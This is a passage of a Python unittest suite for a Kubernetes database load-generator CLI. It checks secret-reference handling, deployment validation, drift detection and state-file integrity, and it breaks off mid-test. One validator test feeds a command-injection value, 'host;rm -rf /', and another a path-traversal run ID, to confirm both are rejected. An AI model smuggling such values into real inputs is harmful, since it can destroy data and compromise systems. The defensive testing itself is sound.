"""Offline unittest suite for tools/loadgen.py and tools/integrity/verify_package.py.

Scope: pure CLI logic. subprocess.run is always mocked, builtins.input is always
mocked, and no AWS/EKS/kubectl/DB/installer is touched. The Deployment fixture is
parsed from the staged workshop manifest so the tests exercise the real contract.
"""
import copy
import hashlib
import io
import json
import subprocess
import os
import shutil
import tempfile
import sys
import unittest
from contextlib import redirect_stdout
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))

import loadgen_cli_fakes as fakes
from loadgen_cli_fakes import (ACCOUNT, CLUSTER, CONTEXT, MYSQL_HOST, PG_HOST, REGION, FakeCluster,
                   hpa, job, live_deployment, plan_args, running_pod)

lg = fakes.load_module()
TMP_ROOT = Path(tempfile.gettempdir()) / 'dbops-loadgen-cli-tests'


def _run_argv(argv, **kwargs):
    """Run a test-built argv list via subprocess.run (list form only, never a shell string).

    Every argv in this file is assembled from fixed test values and repository paths.
    """
    if isinstance(argv, (str, bytes)):
        raise TypeError("argv must be a sequence of arguments, not a command string")
    positional = [argv]
    return subprocess.run(*positional, **kwargs)



def setUpModule():
    TMP_ROOT.mkdir(parents=True, exist_ok=True)


class Base(unittest.TestCase):
    def setUp(self):
        self.dir = Path(tempfile.mkdtemp(dir=TMP_ROOT))
        self.addCleanup(shutil.rmtree, self.dir, True)
        self.files = {'load-generator': {'run-bounded.sh': '#!/bin/bash\n', 'mysql-loadgen.sh': 'x\n'},
                      'mysql': {'07_lock_blocking_chain.sql': 'select 1;\n'},
                      'postgresql': {'07_lock_blocking_chain.sql': 'select 1;\n'}}
        self.rid = 'dbops-lg-0123456789ab'

    def build(self, engine='mysql', dep=None, **kw):
        args = plan_args(lg, engine=engine, **kw)
        return lg.build(args, dep if dep is not None else live_deployment(engine), self.files, self.rid)

    def assertError(self, fragment, fn, *a, **kw):
        with self.assertRaises(lg.Error) as ctx:
            fn(*a, **kw)
        self.assertIn(fragment, str(ctx.exception))
        return ctx.exception


class TestStagedContractFixture(Base):
    """The fixture must stay faithful to the staged manifest, or every later test lies."""

    def test_both_engine_deployments_present(self):
        deps = fakes.staged_deployments()
        self.assertEqual(set(deps), {'mysql-load-generator', 'postgresql-load-generator'})
        for name, dep in deps.items():
            self.assertEqual(dep['metadata']['namespace'], lg.NS)
            self.assertEqual([c['name'] for c in dep['spec']['template']['spec']['containers']], ['loadgen'])

    def test_pg_contract_has_admin_init_and_state_volume(self):
        pg = fakes.staged_deployments()['postgresql-load-generator']['spec']['template']['spec']
        self.assertEqual([c['name'] for c in pg['initContainers']], ['pg-workshop-preparation'])
        self.assertEqual({v['name'] for v in pg['volumes']}, {'workshop-state', 'loadgen-scripts', 'scenario-sql'})

    def test_secrets_are_references_only_in_staged_manifest(self):
        for dep in fakes.staged_deployments().values():
            spec = dep['spec']['template']['spec']
            for c in spec.get('initContainers', []) + spec['containers']:
                for e in c['env']:
                    if 'PASSWORD' in e['name'] or 'PWD' in e['name']:
                        self.assertNotIn('value', e, e['name'])
                        self.assertEqual(set(e['valueFrom']), {'secretKeyRef'})

    def test_unrendered_placeholders_are_rejected(self):
        dep = live_deployment('mysql', rendered=False)
        self.assertError('미치환', self.build, 'mysql', dep)


class TestCases(Base):
    def test_only_case_07_is_selectable(self):
        for raw in ['07', '7', '7,07, 7', ' 07 ', '007']:
            self.assertEqual(lg.cases(raw), ['07'], raw)

    def test_other_cases_and_all_are_rejected(self):
        for raw in ['all', '1', '01', '06', '08', '11', '14', '7,8', '07 11', '1,2 3', ' 14,1 ', '0', '15', '99', '70', '77',
                    'x', '-7', '7.0', '07a', 'All', '7;8']:
            self.assertError('07만', lg.cases, raw)

    def test_empty_selection_is_rejected(self):
        for raw in ['', '  ', ',', ' , ']:
            self.assertError('빈 케이스', lg.cases, raw)


class TestBuildBothEngines(Base):
    def test_mysql_plan_preserves_environment_and_rewrites_entrypoint(self):
        p = self.build('mysql')
        spec = p['objects'][-1]['spec']['template']['spec']
        c = spec['containers'][0]
        env = {e['name']: e for e in c['env']}
        self.assertEqual(env['MYSQL_USER']['value'], 'dbadmin')
        self.assertEqual(env['MYSQL_PORT']['value'], '3306')
        self.assertEqual(env['MYSQL_PWD']['valueFrom']['secretKeyRef'],
                         {'name': 'workshop-loadgen-db', 'key': 'mysql-password'})
        self.assertEqual(env['WORKSHOP_ENABLED_CASES']['value'], '07')
        self.assertEqual(env['LOADGEN_MODE']['value'], 'load')
        self.assertEqual(env['LOADGEN_SECONDS']['value'], '600')
        self.assertEqual(env['LOADGEN_ENGINE']['value'], 'mysql')
        self.assertEqual(c['command'], ['/bin/bash', '/loadgen/run-bounded.sh'])
        self.assertNotIn('args', c)
        self.assertTrue(c['image'].startswith('public.ecr.aws/docker/library/python:3.12.12-slim-bookworm@sha256:'))
        self.assertNotIn('mysql:8', c['image'])
        self.assertEqual(c['resources']['limits'], {'cpu': '500m', 'memory': '256Mi'})
        self.assertEqual(spec['restartPolicy'], 'Never')
        self.assertIs(spec['automountServiceAccountToken'], False)
        self.assertEqual(spec['terminationGracePeriodSeconds'], 60)
        self.assertEqual(p['host'], MYSQL_HOST)
        self.assertEqual(p['original_replicas'], 1)
        self.assertEqual(p['selector'], 'app=mysql-load-generator')

    def test_source_files_inject_mysql_client_into_scripts_configmap_only(self):
        files = lg.source_files()
        self.assertIn('dbops-mysql.py', files['load-generator'])
        self.assertRegex(files['load-generator']['requirements-mysql.txt'], r'PyMySQL==1\.2\.3 --hash=sha256:[0-9a-f]{64}')
        self.assertNotIn('dbops-mysql.py', files['mysql'])
        self.assertNotIn('dbops-mysql.py', files['postgresql'])

    def test_mysql_has_no_state_volume_and_pg_does(self):
        my = self.build('mysql')['objects'][-1]['spec']['template']['spec']
        self.assertEqual([v['name'] for v in my['volumes']], ['loadgen-scripts', 'scenario-sql'])
        pg = self.build('postgresql', cases='07')['objects'][-1]['spec']['template']['spec']
        self.assertEqual([v['name'] for v in pg['volumes']], ['loadgen-scripts', 'scenario-sql', 'workshop-state'])
        self.assertEqual(pg['volumes'][2]['emptyDir'], {})

    def test_configmaps_are_immutable_run_scoped_and_engine_scoped(self):
        p = self.build('postgresql')
        cms = [o for o in p['objects'] if o['kind'] == 'ConfigMap']
        self.assertEqual([o['metadata']['name'] for o in cms], [f'{self.rid}-scripts', f'{self.rid}-sql'])
        for o in cms:
            self.assertTrue(o['immutable'])
            self.assertEqual(o['metadata']['namespace'], lg.NS)
            self.assertEqual(o['metadata']['labels'], {lg.LABEL: self.rid})
        self.assertEqual(cms[0]['data'], self.files['load-generator'])
        self.assertEqual(cms[1]['data'], self.files['postgresql'])
        spec = p['objects'][-1]['spec']['template']['spec']
        self.assertEqual(spec['volumes'][0]['configMap'], {'name': f'{self.rid}-scripts', 'defaultMode': 0o555})
        self.assertEqual(spec['volumes'][1]['configMap'], {'name': f'{self.rid}-sql'})

    def test_job_is_bounded_and_single_shot(self):
        p = self.build('mysql', seconds=300)
        jb = p['objects'][-1]
        self.assertEqual(jb['apiVersion'], 'batch/v1')
        self.assertEqual(jb['metadata']['name'], self.rid)
        self.assertEqual(jb['spec']['backoffLimit'], 0)
        self.assertEqual(jb['spec']['activeDeadlineSeconds'], 900)
        self.assertEqual((jb['spec']['parallelism'], jb['spec']['completions']), (1, 1))

    def test_readiness_probe_is_regenerated_not_inherited(self):
        dep = live_deployment('mysql')
        dep['spec']['template']['spec']['containers'][0]['readinessProbe']['initialDelaySeconds'] = 30
        probe = self.build('mysql', dep)['objects'][-1]['spec']['template']['spec']['containers'][0]['readinessProbe']
        self.assertEqual(probe['initialDelaySeconds'], 15)
        self.assertEqual(probe['periodSeconds'], 10)
        self.assertEqual(probe['failureThreshold'], 1)
        self.assertEqual(probe['exec']['command'][-1], "grep -q '^OK ' /tmp/loadgen-status/health")

    def test_pg_init_is_reused_with_secret_refs_only(self):
        p = self.build('postgresql')
        init = p['objects'][-1]['spec']['template']['spec']['initContainers'][0]
        ienv = {e['name']: e for e in init['env']}
        self.assertEqual(init['command'], ['/bin/bash', '/loadgen/pg-loadgen-init.sh'])
        self.assertEqual(ienv['WORKSHOP_ENABLED_CASES']['value'], '07')
        self.assertEqual(ienv['PGHOST']['value'], PG_HOST)
        self.assertEqual(ienv['PGUSER']['value'], 'dbadmin')
        self.assertEqual(ienv['PGPASSWORD']['valueFrom']['secretKeyRef']['key'], 'pg-password')
        self.assertEqual(ienv['PG_LOADGEN_PASSWORD']['valueFrom']['secretKeyRef']['key'], 'pg-loadgen-password')
        for e in init['env']:
            if 'PASSWORD' in e['name']:
                self.assertNotIn('value', e)

    def test_plan_record_carries_drift_anchors(self):
        dep = live_deployment('mysql', resource_version='5150')
        p = self.build('mysql', dep)
        self.assertEqual(p['deployment_uid'], dep['metadata']['uid'])
        self.assertEqual(p['deployment_resource_version'], '5150')
        self.assertEqual(p['deployment_spec_hash'], lg.digest(dep['spec']))
        self.assertEqual(p['source_hash'], lg.digest(self.files))
        self.assertEqual(p['version'], 1)

    def test_seconds_and_case_guards(self):
        self.assertError('180..1800', self.build, 'mysql', None, seconds=179)
        self.assertError('180..1800', self.build, 'mysql', None, seconds=1801)
        for engine in ('mysql', 'postgresql'):
            self.assertError('07만', self.build, engine, None, cases='all')
            self.assertError('07만', self.build, engine, None, cases='01')
            self.assertError('07만', self.build, engine, None, cases='07 11')
            self.assertEqual(self.build(engine, cases='7')['cases'], ['07'])

    def test_generator_installed_from_an_earlier_manifest_is_still_accepted(self):
        # Earlier manifests carried settings of scenarios that no longer exist. They are copied as they are.
        dep = live_deployment('mysql')
        dep['spec']['template']['spec']['containers'][0]['env'] += [
            {'name': 'WORKSHOP_CONN_COUNT', 'value': '60'}, {'name': 'WORKSHOP_STORAGE_CAP_MB', 'value': '2000'},
            {'name': 'WS12_RPT_PASSWORD', 'valueFrom': {'secretKeyRef': {
                'name': 'workshop-loadgen-db', 'key': 'ws12-rpt-password', 'optional': True}}}]
        env = {e['name']: e for e in self.build('mysql', dep)['objects'][-1]['spec']['template']['spec']['containers'][0]['env']}
        self.assertEqual(env['WORKSHOP_CONN_COUNT']['value'], '60')
        self.assertEqual(env['WS12_RPT_PASSWORD']['valueFrom']['secretKeyRef']['optional'], True)
        self.assertEqual(env['WORKSHOP_ENABLED_CASES']['value'], '07')
        pg = live_deployment('postgresql')
        pg['spec']['template']['spec']['initContainers'][0]['env'].append({'name': 'PG12_METRICS_ENABLED', 'value': 'false'})
        init = self.build('postgresql', pg)['objects'][-1]['spec']['template']['spec']['initContainers'][0]
        self.assertEqual({e['name']: e for e in init['env']}['WORKSHOP_ENABLED_CASES']['value'], '07')


class TestSecretAndEnvRefusals(Base):
    def mutate(self, engine='mysql', fn=None):
        dep = live_deployment(engine)
        fn(dep['spec']['template']['spec']['containers'][0], dep)
        return dep

    def test_plaintext_password_value_rejected(self):
        def f(c, _):
            c['env'] = [e for e in c['env'] if e['name'] != 'MYSQL_PWD']
            c['env'].append({'name': 'MYSQL_PWD', 'value': 'hunter2'})
        self.assertError('평문 비밀번호', self.build, 'mysql', self.mutate(fn=f))

    def test_plaintext_pg_loadgen_password_in_init_rejected(self):
        dep = live_deployment('postgresql')
        init = dep['spec']['template']['spec']['initContainers'][0]
        init['env'] = [{'name': 'PG_LOADGEN_PASSWORD', 'value': 'x' * 48} if e['name'] == 'PG_LOADGEN_PASSWORD'
                       else e for e in init['env']]
        self.assertError('평문 비밀번호', self.build, 'postgresql', dep)

    def test_envfrom_rejected(self):
        self.assertError('envFrom', self.build, 'mysql',
                         self.mutate(fn=lambda c, _: c.__setitem__('envFrom', [{'secretRef': {'name': 's'}}])))

    def test_unknown_env_name_rejected(self):
        self.assertError('지원하지 않거나', self.build, 'mysql',
                         self.mutate(fn=lambda c, _: c['env'].append({'name': 'AWS_SECRET_ACCESS_KEY', 'value': 'v'})))

    def test_duplicate_env_rejected(self):
        self.assertError('중복', self.build, 'mysql',
                         self.mutate(fn=lambda c, _: c['env'].append({'name': 'MYSQL_PORT', 'value': '3307'})))

    def test_non_secret_valuefrom_rejected(self):
        def f(c, _):
            c['env'] = [{'name': 'MYSQL_PWD', 'valueFrom': {'fieldRef': {'fieldPath': 'metadata.name'}}}
                        if e['name'] == 'MYSQL_PWD' else e for e in c['env']]
        self.assertError('Secret 참조만', self.build, 'mysql', self.mutate(fn=f))

    def test_configmap_key_reference_rejected(self):
        def f(c, _):
            c['env'] = [{'name': 'MYSQL_PWD', 'valueFrom': {'configMapKeyRef': {'name': 'cm', 'key': 'k'}}}
                        if e['name'] == 'MYSQL_PWD' else e for e in c['env']]
        self.assertError('Secret 참조만', self.build, 'mysql', self.mutate(fn=f))

    def test_missing_password_reference_rejected(self):
        self.assertError('비밀번호 Secret 참조 없음', self.build, 'mysql', self.mutate(
            fn=lambda c, _: c.__setitem__('env', [e for e in c['env'] if e['name'] != 'MYSQL_PWD'])))

    def test_missing_host_literal_rejected(self):
        self.assertError('DB주소 리터럴 없음', self.build, 'mysql', self.mutate(
            fn=lambda c, _: c.__setitem__('env', [e for e in c['env'] if e['name'] != 'MYSQL_HOST'])))

    def test_bad_host_format_rejected(self):
        for bad in ['host;rm -rf /', 'host name', '-leading', 'a', 'http://host']:
            def f(c, _, bad=bad):
                for e in c['env']:
                    if e['name'] == 'MYSQL_HOST':
                        e['value'] = bad
            self.assertError('DB주소 형식 오류', self.build, 'mysql', self.mutate(fn=f))

    def test_pg_requires_non_admin_role(self):
        dep = live_deployment('postgresql')
        for e in dep['spec']['template']['spec']['containers'][0]['env']:
            if e['name'] == 'PGUSER':
                e['value'] = 'dbadmin'
        self.assertError('workshop_loadgen 전용', self.build, 'postgresql', dep)

    def test_secret_values_never_materialise_in_plan(self):
        text = json.dumps(self.build('postgresql'), ensure_ascii=False)
        self.assertIn('secretKeyRef', text)
        self.assertNotIn('pg-loadgen-password"$', text)
        for leak in ['hunter2', 'stringData', 'base64']:
            self.assertNotIn(leak, text)


class TestPgInitContract(Base):
    def test_missing_pg_init_rejected(self):
        dep = live_deployment('postgresql')
        dep['spec']['template']['spec'].pop('initContainers')
        self.assertError('PG 관리자 init 계약 불일치', self.build, 'postgresql', dep)

    def test_empty_pg_init_list_rejected(self):
        dep = live_deployment('postgresql')
        dep['spec']['template']['spec']['initContainers'] = []
        self.assertError('PG 관리자 init 계약 불일치', self.build, 'postgresql', dep)

    def test_renamed_or_extra_pg_init_rejected(self):
        dep = live_deployment('postgresql')
        dep['spec']['template']['spec']['initContainers'][0]['name'] = 'pg-helper'
        self.assertError('PG 관리자 init 계약 불일치', self.build, 'postgresql', dep)
        dep2 = live_deployment('postgresql')
        inits = dep2['spec']['template']['spec']['initContainers']
        inits.append(copy.deepcopy(inits[0]))
        self.assertError('PG 관리자 init 계약 불일치', self.build, 'postgresql', dep2)

    def test_init_host_mismatch_rejected(self):
        dep = live_deployment('postgresql')
        for e in dep['spec']['template']['spec']['initContainers'][0]['env']:
            if e['name'] == 'PGHOST':
                e['value'] = 'other-pg.ap-northeast-2.rds.amazonaws.com'
        self.assertError('PG init과 부하 DB 주소 불일치', self.build, 'postgresql', dep)

    def test_init_secret_missing_rejected(self):
        dep = live_deployment('postgresql')
        init = dep['spec']['template']['spec']['initContainers'][0]
        init['env'] = [e for e in init['env'] if e['name'] != 'PG_LOADGEN_PASSWORD']
        self.assertError('PG init Secret 누락', self.build, 'postgresql', dep)

    def test_init_and_load_password_reference_must_match(self):
        dep = live_deployment('postgresql')
        init = dep['spec']['template']['spec']['initContainers'][0]
        for e in init['env']:
            if e['name'] == 'PG_LOADGEN_PASSWORD':
                e['valueFrom']['secretKeyRef']['key'] = 'pg-password'
        self.assertError('비밀번호 참조 불일치', self.build, 'postgresql', dep)

    def test_mysql_initcontainer_rejected(self):
        dep = live_deployment('mysql')
        dep['spec']['template']['spec']['initContainers'] = [{'name': 'x', 'image': 'busybox'}]
        self.assertError('MySQL initContainer', self.build, 'mysql', dep)


class TestDeploymentShapeRefusals(Base):
    def test_wrong_deployment_name_or_namespace(self):
        dep = live_deployment('mysql')
        dep['metadata']['name'] = 'postgresql-load-generator'
        self.assertError('Deployment 불일치', self.build, 'mysql', dep)
        dep2 = live_deployment('mysql')
        dep2['metadata']['namespace'] = 'default'
        self.assertError('Deployment 불일치', self.build, 'mysql', dep2)

    def test_deleting_deployment_rejected(self):
        dep = live_deployment('mysql')
        dep['metadata']['deletionTimestamp'] = '2026-11-06T00:00:00Z'
        self.assertError('삭제 중', self.build, 'mysql', dep)

    def test_host_namespace_sharing_rejected(self):
        for key in ['hostNetwork', 'hostPID', 'hostIPC', 'ephemeralContainers']:
            dep = live_deployment('mysql')
            dep['spec']['template']['spec'][key] = True if key != 'ephemeralContainers' else [{'name': 'dbg'}]
            self.assertError('host 공유', self.build, 'mysql', dep)

    def test_multiple_or_renamed_containers_rejected(self):
        dep = live_deployment('mysql')
        dep['spec']['template']['spec']['containers'].append({'name': 'sidecar', 'image': 'x'})
        self.assertError('단일 컨테이너', self.build, 'mysql', dep)
        dep2 = live_deployment('mysql')
        dep2['spec']['template']['spec']['containers'][0]['name'] = 'worker'
        self.assertError('단일 컨테이너', self.build, 'mysql', dep2)

    def test_unexpected_volume_rejected(self):
        dep = live_deployment('mysql')
        dep['spec']['template']['spec']['volumes'].append({'name': 'host', 'hostPath': {'path': '/'}})
        self.assertError('예상하지 못한 볼륨', self.build, 'mysql', dep)

    def test_pg_without_state_volume_rejected(self):
        dep = live_deployment('postgresql')
        spec = dep['spec']['template']['spec']
        spec['volumes'] = [v for v in spec['volumes'] if v['name'] != 'workshop-state']
        self.assertError('예상하지 못한 볼륨', self.build, 'postgresql', dep)

    def test_composite_selector_rejected(self):
        dep = live_deployment('mysql')
        dep['spec']['selector']['matchExpressions'] = [{'key': 'a', 'operator': 'Exists'}]
        self.assertError('복합 Deployment selector', self.build, 'mysql', dep)
        dep2 = live_deployment('mysql')
        dep2['spec']['selector'] = {'matchLabels': {}}
        self.assertError('복합 Deployment selector', self.build, 'mysql', dep2)

    def test_restart_hooks_require_manual_review(self):
        for key in ['livenessProbe', 'startupProbe', 'lifecycle']:
            dep = live_deployment('mysql')
            dep['spec']['template']['spec']['containers'][0][key] = {'exec': {'command': ['true']}}
            self.assertError(key, self.build, 'mysql', dep)

    def test_privileged_container_rejected(self):
        dep = live_deployment('postgresql')
        dep['spec']['template']['spec']['initContainers'][0]['securityContext'] = {'privileged': True}
        self.assertError('privileged', self.build, 'postgresql', dep)

    def test_mount_path_and_subpath_contract(self):
        dep = live_deployment('mysql')
        dep['spec']['template']['spec']['containers'][0]['volumeMounts'][0]['mountPath'] = '/scripts'
        self.assertError('볼륨 마운트 계약', self.build, 'mysql', dep)
        dep2 = live_deployment('mysql')
        dep2['spec']['template']['spec']['containers'][0]['volumeMounts'][0]['subPath'] = 'run.sh'
        self.assertError('부분 마운트', self.build, 'mysql', dep2)
        dep3 = live_deployment('mysql')
        for m in dep3['spec']['template']['spec']['containers'][0]['volumeMounts']:
            if m['name'] == 'scenario-sql':
                m['mountPath'] = '/sql'
        self.assertError('SQL 경로 계약', self.build, 'mysql', dep3)


class TestRunLabels(Base):
    """Pod labels must be preserved (NetworkPolicy selectors depend on them) and
    extended with one unique run label so this run is addressable on its own."""

    def test_original_pod_labels_are_preserved_and_run_label_added(self):
        for engine in ['mysql', 'postgresql']:
            dep = live_deployment(engine)
            original = dep['spec']['template']['metadata']['labels']
            labels = self.build(engine, dep)['objects'][-1]['spec']['template']['metadata']['labels']
            for name, value in original.items():
                self.assertEqual(labels[name], value, f'{engine}/{name}')
            self.assertEqual(labels[lg.LABEL], self.rid)
            self.assertEqual(set(labels), set(original) | {lg.LABEL})

    def test_deployment_selector_labels_survive_for_network_policy(self):
        for engine in ['mysql', 'postgresql']:
            dep = live_deployment(engine)
            selector = dep['spec']['selector']['matchLabels']
            labels = self.build(engine, dep)['objects'][-1]['spec']['template']['metadata']['labels']
            self.assertEqual({n: labels[n] for n in selector}, selector)

    def test_extra_policy_labels_are_carried_over(self):
        dep = live_deployment('mysql')
        dep['spec']['template']['metadata']['labels']['netpol'] = 'db-egress-allowed'
        labels = self.build('mysql', dep)['objects'][-1]['spec']['template']['metadata']['labels']
        self.assertEqual(labels['netpol'], 'db-egress-allowed')

    def test_preexisting_run_label_on_source_pod_is_rejected(self):
        dep = live_deployment('mysql')
        dep['spec']['template']['metadata']['labels'][lg.LABEL] = 'dbops-lg-aaaaaaaaaaaa'
        self.assertError('이미 실행 라벨', self.build, 'mysql', dep)

    def test_job_and_configmaps_carry_only_the_run_label(self):
        for o in self.build('postgresql')['objects']:
            self.assertEqual(o['metadata']['labels'], {lg.LABEL: self.rid})
            self.assertEqual(o['metadata']['namespace'], lg.NS)

    def test_run_label_is_unique_per_run_so_inspect_stop_stay_scoped(self):
        a = self.build('mysql')['objects'][-1]['spec']['template']['metadata']['labels'][lg.LABEL]
        args = plan_args(lg, engine='mysql')
        b = lg.build(args, live_deployment('mysql'), self.files, 'dbops-lg-ba9876543210')
        self.assertNotEqual(a, b['objects'][-1]['spec']['template']['metadata']['labels'][lg.LABEL])


class TestIdentityGuards(Base):
    def identity(self, mutate=None, account=ACCOUNT):
        import argparse
        fake = FakeCluster()
        if mutate:
            mutate(fake)
        args = plan_args(lg)
        args = argparse.Namespace(**{**vars(args), 'account': account})
        with mock.patch.object(lg.subprocess, 'run', fake.run):
            return fake, lg.identity(args)

    def test_happy_path_returns_cluster_arn_and_only_reads(self):
        fake, arn = self.identity()
        self.assertEqual(arn, fakes.CLUSTER_ARN)
        self.assertEqual(fake.verbs(), ['aws sts', 'aws eks', 'config'])

    def test_account_format_and_mismatch_rejected(self):
        for bad in ['12345', '1234567890123', 'abcdefghijkl', '']:
            self.assertError('12자리', self.identity, None, bad)
        self.assertError('현재 AWS 계정 불일치', self.identity, lambda f: setattr(f, 'sts_account', '999999999999'))

    def test_cluster_not_active_or_foreign_account(self):
        self.assertError('EKS 계정/상태', self.identity, lambda f: setattr(f, 'cluster_status', 'CREATING'))
        self.assertError('EKS 계정/상태', self.identity, lambda f: setattr(
            f, 'cluster_arn', 'arn:aws:eks:ap-northeast-2:210987654321:cluster/other'))

    def test_context_must_point_at_the_named_cluster(self):
        self.assertError('kubectl 컨텍스트', self.identity, lambda f: setattr(
            f, 'config_clusters', [{'cluster': {'server': 'https://elsewhere'}}]))
        self.assertError('kubectl 컨텍스트', self.identity, lambda f: setattr(
            f, 'config_clusters', [{'cluster': {'server': fakes.ENDPOINT}}, {'cluster': {'server': 'x'}}]))

    def test_insecure_tls_context_rejected(self):
        self.assertError('TLS', self.identity, lambda f: setattr(
            f, 'config_clusters', [{'cluster': {'server': fakes.ENDPOINT, 'insecure-skip-tls-verify': True}}]))

    def test_failed_command_message_hides_stderr(self):
        err = self.assertError('실패(rc=255)', self.identity,
                               lambda f: f.fail.append((lambda argv: argv[:2] == ['aws', 'sts'], 255)))
        self.assertNotIn('secret-ish', str(err))


class TestDriftDetection(Base):
    def live(self, p, fake, **kw):
        with mock.patch.object(lg.subprocess, 'run', fake.run):
            return lg.verify_live(p, **kw)

    def test_no_drift_passes(self):
        p = self.build('mysql')
        d = self.live(p, FakeCluster('mysql', deployment=live_deployment('mysql')), require_unchanged=True)
        self.assertEqual(d['metadata']['uid'], p['deployment_uid'])

    def test_uid_replacement_rejected(self):
        p = self.build('mysql')
        dep = live_deployment('mysql')
        dep['metadata']['uid'] = 'ffffffff-0000-4000-8000-ffffffffffff'
        self.assertError('교체', self.live, p, FakeCluster('mysql', deployment=dep))

    def test_resource_version_drift_only_blocks_when_unchanged_required(self):
        p = self.build('mysql')
        dep = live_deployment('mysql', resource_version='9999')
        self.assertError('plan을 다시 생성', self.live, p, FakeCluster('mysql', deployment=dep),
                         require_unchanged=True)
        self.assertTrue(self.live(p, FakeCluster('mysql', deployment=dep)))

    def test_spec_hash_drift_rejected_even_with_same_resource_version(self):
        p = self.build('mysql')
        dep = live_deployment('mysql')
        dep['spec']['template']['spec']['containers'][0]['image'] = 'mysql:8.4'
        self.assertError('plan을 다시 생성', self.live, p, FakeCluster('mysql', deployment=dep),
                         require_unchanged=True)


class TestNoCompetitors(Base):
    def check(self, hpas, jobs):
        p = self.build('mysql')
        fake = FakeCluster('mysql', hpas=hpas, jobs=jobs)
        with mock.patch.object(lg.subprocess, 'run', fake.run):
            lg.no_competitors(p)
        return fake

    def test_clean_namespace_passes(self):
        fake = self.check([], [job('old-run')])
        self.assertEqual(fake.verbs(), ['get', 'get', 'get'])       # hpa, jobs, the run lock

    def test_lock_left_by_an_earlier_run_is_named_with_the_way_out(self):
        """Found live: a run that ended by its time limit without `stop` left its lock, and the next start
        failed with only "kubectl --context 실패"."""
        p = self.build('mysql')
        fake = FakeCluster('mysql', hpas=[], jobs=[job('dbops-lg-earlier00000')])
        fake.store[('configmap', 'dbops-loadgen-lock-mysql')] = {'kind': 'ConfigMap', 'metadata': {'name': 'dbops-loadgen-lock-mysql'},
                                                                 'data': {'run': 'dbops-lg-earlier00000'}}
        with mock.patch.object(lg.subprocess, 'run', fake.run):
            err = self.assertError('잠금', lg.no_competitors, p)
        self.assertIn('dbops-lg-earlier00000', str(err))
        self.assertIn('stop', str(err))
        self.assertIn('delete job,configmap -l', str(err))

    def test_hpa_on_target_deployment_rejected(self):
        self.assertError('HPA', self.check, [hpa('mysql-load-generator')], [])

    def test_unrelated_hpa_allowed(self):
        self.check([hpa('other-app'), hpa('mysql-load-generator', kind='StatefulSet')], [])

    def test_unfinished_job_rejected(self):
        err = self.assertError('미종료 Job', self.check, [], [job('dbops-lg-aaaaaaaaaaaa', terminal=False)])
        self.assertIn('dbops-lg-aaaaaaaaaaaa', str(err))

    def test_job_without_status_rejected(self):
        self.assertError('미종료 Job', self.check, [], [{'metadata': {'name': 'half'}, 'status': {}}])

    def test_failed_job_counts_as_terminal(self):
        self.check([], [job('x', condition='Failed')])


class TestStateFile(Base):
    def write_plan(self, p, hash_override=None):
        lg.save(self.dir, 'plan.json', p)
        lg.save(self.dir, 'PLAN.sha256', (hash_override or lg.digest(p)) + '\n')

    def test_roundtrip(self):
        p = self.build('mysql')
        self.write_plan(p)
        self.assertEqual(lg.safe_state(self.dir), p)

    def test_tampered_plan_detected(self):
        p = self.build('mysql')
        self.write_plan(p)
        bad = json.loads((self.dir / 'plan.json').read_text(encoding='utf-8'))
        bad['seconds'] = 1800
        (self.dir / 'plan.json').write_text(json.dumps(bad), encoding='utf-8')
        self.assertError('plan 해시 불일치', lg.safe_state, self.dir)

    def test_tampered_hash_detected(self):
        self.write_plan(self.build('mysql'), hash_override='0' * 64)
        self.assertError('plan 해시 불일치', lg.safe_state, self.dir)

    def test_bad_run_id_rejected(self):
        for rid in ['evil-run', 'dbops-lg-XYZ', 'dbops-lg-0123456789abc', '../escape']:
            p = self.build('mysql')
            p['run'] = rid
            self.write_plan(p)
            self.assertError('잘못된 실행 ID', lg.safe_state, self.dir)

    def test_engine_deployment_mismatch_rejected(self):
        p = self.build('mysql')
        p['deployment'] = 'postgresql-load-generator'
        self.write_plan(p)
        self.assertError('잘못된 Deployment', lg.safe_state, self.dir)

    def test_save_is_atomic_and_leaves_no_temp_files(self):
        lg.save(self.dir, 'plan.json', {'a': 1})
        lg.save(self.dir, 'plan.json', {'a': 2})
        self.assertEqual(sorted(p.name for p in self.dir.iterdir()), ['plan.json'])
        self.assertEqual(json.loads((self.dir / 'plan.json').read_text(encoding='utf-8')), {'a': 2})
        self.assertTrue((self.dir / 'plan.json').read_bytes().endswith(b'}\n'))
        self.assertNotIn(b'\r\n', (self.dir / 'plan.json').read_bytes())
        if os.name != 'nt':
            self.assertEqual(oct(os.stat(self.dir / 'plan.json').st_mode)[-3:], '600')

    def test_digest_is_order_independent_and_type_sensitive(self):
        self.assertEqual(lg.digest({'a': 1, 'b': 2}), lg.digest({'b': 2, 'a': 1}))
        self.assertNotEqual(lg.digest({'a': 1}), lg.digest({'a': '1'}))


class TestPlanCommandIsReadOnly(Base):
    def argv(self, engine='mysql', state=None, extra=()):
        return ['plan', '--account', ACCOUNT, '--cluster', CLUSTER, '--region', REGION,
                '--context', CONTEXT, '--engine', engine, '--state', str(state), *extra]

    def plan(self, engine='mysql', extra=(), fake=None, state=None):
        state = state or self.dir / 'run1'
        fake = fake or FakeCluster(engine, deployment=live_deployment(engine))
        buf = io.StringIO()
        with mock.patch.object(lg.subprocess, 'run', fake.run), redirect_stdout(buf):
            rc = lg.main(self.argv(engine, state, extra))
        return rc, state, fake, buf.getvalue()

    def test_plan_only_issues_read_calls(self):
        rc, state, fake, out = self.plan()
        self.assertEqual(rc, 0)
        self.assertEqual(fake.verbs(), ['aws sts', 'aws eks', 'config', 'get', 'get', 'get', 'get'])
        for argv in fake.kubectl_calls():
            self.assertIn(argv[0], fakes.READ_ONLY_KUBECTL)
            self.assertNotIn(argv[0], fakes.MUTATING_KUBECTL)
        self.assertEqual((fake.created, fake.dry_run, fake.patches, fake.deleted), ([], [], [], []))
        self.assertIn('AWS/Kubernetes/DB 변경 없음', out)
        self.assertIn('Secret값 조회 없음', out)

    def test_plan_writes_verifiable_state_with_tight_permissions(self):
        rc, state, fake, out = self.plan()
        p = json.loads((state / 'plan.json').read_text(encoding='utf-8'))
        self.assertEqual((state / 'PLAN.sha256').read_text().strip(), lg.digest(p))
        self.assertEqual(lg.safe_state(state), p)
        self.assertRegex(p['run'], r'^dbops-lg-[0-9a-f]{12}$')
        self.assertEqual(sorted(f.name for f in state.iterdir()), ['PLAN.sha256', 'plan.json'])
        if os.name != 'nt':
            self.assertEqual(oct(os.stat(state).st_mode)[-3:], '700')

    def test_plan_refuses_existing_state_directory(self):
        state = self.dir / 'run1'
        state.mkdir()
        fake = FakeCluster('mysql')
